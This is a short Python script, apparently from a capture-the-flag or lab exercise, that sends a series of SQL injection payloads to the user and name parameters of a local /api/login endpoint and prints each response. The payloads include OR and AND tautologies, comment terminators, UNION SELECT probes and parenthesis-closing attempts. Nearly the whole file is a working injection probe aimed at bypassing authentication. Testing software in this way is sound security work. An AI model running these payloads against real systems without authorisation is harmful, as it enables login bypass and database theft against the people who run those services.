import urllib.request

base = "http://127.0.0.1:26785"

# Let's look at different responses in detail
# First, check if UNION on login works with user param
tests = [
    # Trying to close the query
    ("test' AND '1'='1", "test", "user-AND-true"),
    ("test", "test' AND '1'='1", "name-AND-true"),
    ("test' OR '1'='1", "test", "user-OR-true"),
    ("test", "test' OR '1'='1", "name-OR-true"),
    # Comments
    ("test'--", "test", "user-comment"),
    ("test", "test'--", "name-comment"),
    # UNION SELECT
    ("' UNION SELECT 1--", "test", "user-union-1"),
    ("test", "' UNION SELECT 1--", "name-union-1"),
    ("' UNION SELECT 'a'--", "test", "user-union-a"),
    ("test", "' UNION SELECT 'a'--", "name-union-a"),
    # Try closing parens
    ("test')--", "test", "user-paren-comment"),
    ("test))--", "test", "user-double-paren-comment"),
    # Both params
    ("' OR '1'='1", "' OR '1'='1", "both-or"),
]

for u, n, desc in tests:
    from urllib.parse import quote
    url = f"{base}/api/login?user={quote(u)}&name={quote(n)}"
    try:
        req = urllib.request.urlopen(url, timeout=5)
        body = req.read().decode()
        print(f"[{desc:25s}] len={len(body):3d} body={body[:120]!r}")
    except Exception as e:
        print(f"[{desc:25s}] ERROR: {e}")

